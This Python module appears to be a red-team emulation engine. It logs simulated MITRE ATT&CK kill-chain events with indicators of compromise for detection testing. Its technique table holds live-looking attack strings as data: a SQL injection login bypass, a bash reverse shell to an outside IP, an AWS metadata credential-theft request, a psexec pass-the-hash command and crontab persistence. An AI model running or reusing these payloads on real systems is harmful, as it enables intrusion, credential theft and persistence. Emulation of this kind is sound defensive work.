"""Adversary Emulation Engine (Red Team).

Simulates multi-stage cyber kill-chain attacks mapped to MITRE ATT&CK Enterprise Matrix:
- T1190: Exploit Public-Facing Application (SQL Injection / Remote Code Execution)
- T1059.004: Command and Scripting Interpreter: Unix Shell (Reverse Shell Drop)
- T1552.005: Unsecured Credentials: Cloud Instance Metadata Service (AWS IMDSv1 Credential Theft)
- T1021.002: Remote Services: SMB / Lateral Movement
- T1496: Resource Hijacking (Cryptomining Pool Connection)
- T1543.003: Persistence: Systemd / Cron Job Injection

Author: Mr. Girish Ramesh Kukreja
"""

import time
import uuid
from typing import Dict, List, Any


class RedAdversaryEmulator:
    """Emulates targeted offensive adversary techniques and produces raw telemetry."""

    TACTIC_MAP = {
        "T1190": {
            "name": "Exploit Public-Facing Application",
            "phase": "Initial Access",
            "severity": "CRITICAL",
            "default_payload": "POST /api/v1/auth/login HTTP/1.1 - body: username=admin' OR 1=1--&password=x",
            "target": "https://api.internal-fintech.net:8443",
            "protocol": "HTTPS"
        },
        "T1059.004": {
            "name": "Unix Shell Execution (Reverse Shell)",
            "phase": "Execution",
            "severity": "CRITICAL",
            "default_payload": "bash -i >& /dev/tcp/198.51.100.23/4444 0>&1",
            "target": "srv-prod-api-01.internal",
            "protocol": "TCP"
        },
        "T1552.005": {
            "name": "Cloud Instance Metadata Exfiltration (IMDSv1)",
            "phase": "Credential Access",
            "severity": "HIGH",
            "default_payload": "GET http://169.254.169.254/latest/meta-data/iam/security-credentials/prod-role HTTP/1.1",
            "target": "http://169.254.169.254",
            "protocol": "HTTP"
        },
        "T1021.002": {
            "name": "Lateral Movement via Remote SMB/RPC",
            "phase": "Lateral Movement",
            "severity": "HIGH",
            "default_payload": "psexec.py administrator@10.0.4.15 -hashes :e52cac67419a9a224a3b108f3fa6cb6d cmd.exe",
            "target": "10.0.4.15:445",
            "protocol": "SMB"
        },
        "T1496": {
            "name": "Cryptojacking Mining Pool Connection",
            "phase": "Impact",
            "severity": "MEDIUM",
            "default_payload": '{"id":1,"method":"login","params":{"login":"wallet_xmr_compromised","pass":"x"}} -> stratum+tcp://xmr-pool.supportxmr.com:3333',
            "target": "185.193.125.10:3333",
            "protocol": "STRATUM"
        },
        "T1543.003": {
            "name": "Persistence via Malicious Cron Job",
            "phase": "Persistence",
            "severity": "HIGH",
            "default_payload": "echo '*/5 * * * * root /tmp/.x11-unix/kworker >/dev/null 2>&1' >> /etc/crontab",
            "target": "srv-prod-api-01.internal:/etc/crontab",
            "protocol": "LOCAL_FILE"
        }
    }

    def __init__(self, simulation_id: str = None):
        self.simulation_id = simulation_id or f"SIM-{uuid.uuid4().hex[:8].upper()}"
        self.execution_history: List[Dict[str, Any]] = []

    def execute_technique(self, technique_id: str, custom_payload: str = None, target_host: str = None) -> Dict[str, Any]:
        """Simulates execution of a single MITRE ATT&CK technique."""
        if technique_id not in self.TACTIC_MAP:
            raise ValueError(f"Unknown technique ID: {technique_id}. Supported: {list(self.TACTIC_MAP.keys())}")

        metadata = self.TACTIC_MAP[technique_id]
        payload = custom_payload or metadata["default_payload"]
        target = target_host or metadata["target"]

        start_time = time.time()
        time.sleep(0.01)
        duration_ms = round((time.time() - start_time) * 1000, 2)

        event = {
            "event_id": f"EVT-{uuid.uuid4().hex[:8].upper()}",
            "simulation_id": self.simulation_id,
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "technique_id": technique_id,
            "technique_name": metadata["name"],
            "tactic_phase": metadata["phase"],
            "severity": metadata["severity"],
            "protocol": metadata["protocol"],
            "target": target,
            "raw_payload": payload,
            "duration_ms": duration_ms,
            "status": "EMULATED_SUCCESS",
            "indicators": self._extract_indicators(technique_id, payload, target)
        }

        self.execution_history.append(event)
        return event

    def run_full_killchain(self) -> List[Dict[str, Any]]:
        """Executes an entire multi-stage cyber kill chain sequentially."""
        killchain_techniques = [
            "T1190",     # 1. Initial Access: SQLi Exploit
            "T1059.004", # 2. Execution: Reverse Shell
            "T1552.005", # 3. Credential Access: IMDSv1 Exfil
            "T1021.002", # 4. Lateral Movement: Remote SMB
            "T1496",     # 5. Impact: Cryptojacking
            "T1543.003"  # 6. Persistence: Cron Dropper
        ]

        results = []
        for tech in killchain_techniques:
            evt = self.execute_technique(tech)
            results.append(evt)
        return results

    def _extract_indicators(self, technique_id: str, payload: str, target: str) -> Dict[str, List[str]]:
        """Extracts high-fidelity Indicators of Compromise (IOCs) from emulated payload."""
        ips = []
        domains = []
        paths = []
        regex_patterns = []

        if "198.51.100.23" in payload:
            ips.append("198.51.100.23")
        if "185.193.125.10" in target or "185.193.125.10" in payload:
            ips.append("185.193.125.10")
        if "10.0.4.15" in payload or "10.0.4.15" in target:
            ips.append("10.0.4.15")

        if "169.254.169.254" in payload:
            ips.append("169.254.169.254")
            paths.append("/latest/meta-data/iam/security-credentials/")

        if "supportxmr.com" in payload:
            domains.append("xmr-pool.supportxmr.com")

        if "/etc/crontab" in target or "/etc/crontab" in payload:
            paths.append("/etc/crontab")
            paths.append("/tmp/.x11-unix/kworker")

        if "OR 1=1" in payload:
            regex_patterns.append(r"(\%27)|(\')|(\-\-)|(\%23)|(#)")

        return {
            "ip_addresses": ips,
            "domains": domains,
            "file_paths": paths,
            "signatures": regex_patterns
        }
